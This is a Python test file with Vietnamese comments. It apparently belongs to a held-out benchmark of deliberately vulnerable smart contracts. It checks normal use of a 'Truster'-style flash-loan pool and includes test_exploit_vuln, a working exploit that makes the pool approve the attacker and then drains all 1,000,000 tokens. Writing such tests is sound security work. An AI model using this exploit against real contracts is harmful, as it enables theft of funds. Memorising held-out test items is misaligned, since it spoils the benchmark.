"""
Heldout truster/TrusterPool (.sol): flashLoan gọi target tuỳ ý với data tuỳ ý, nhân danh pool.
Bối cảnh: pool giữ 1.000.000 USDC; attacker không có gì.
Kịch bản: attacker vay 0 token, target = token, data = approve(attacker, toàn bộ) → transferFrom hết tiền của pool.
"""
import boa
import pytest
from eth_abi import encode
from eth_utils import function_signature_to_4byte_selector as selector

from tests.conftest import E18, load_heldout

GROUP, EXT = "truster", ".sol"
POOL = 1_000_000 * E18


@pytest.fixture
def pool(usdc):
    p = load_heldout(GROUP, "Vuln_TrusterPool" + EXT, usdc.address)
    usdc.mint(p.address, POOL)
    return p


def call_data(sig, types, args):
    return selector(sig) + encode(types, args)


def test_normal_usage(pool, usdc, alice):
    """Vay rồi không trả → revert "repay failed"; vay 0 với một lời gọi chỉ đọc → thành công, số dư không đổi."""
    with boa.env.prank(alice), boa.reverts("repay failed"):
        pool.flashLoan(100 * E18, alice, usdc.address, call_data("balanceOf(address)", ["address"], [alice]))
    with boa.env.prank(alice):
        pool.flashLoan(0, alice, usdc.address, call_data("balanceOf(address)", ["address"], [alice]))
    assert usdc.balanceOf(pool.address) == POOL and usdc.balanceOf(alice) == 0


def test_exploit_vuln(pool, usdc, attacker):
    with boa.env.prank(attacker):
        pool.flashLoan(0, attacker, usdc.address,
                       call_data("approve(address,uint256)", ["address", "uint256"], [attacker, POOL]))
        usdc.transferFrom(pool.address, attacker, POOL)
    assert usdc.balanceOf(attacker) == POOL and usdc.balanceOf(pool.address) == 0
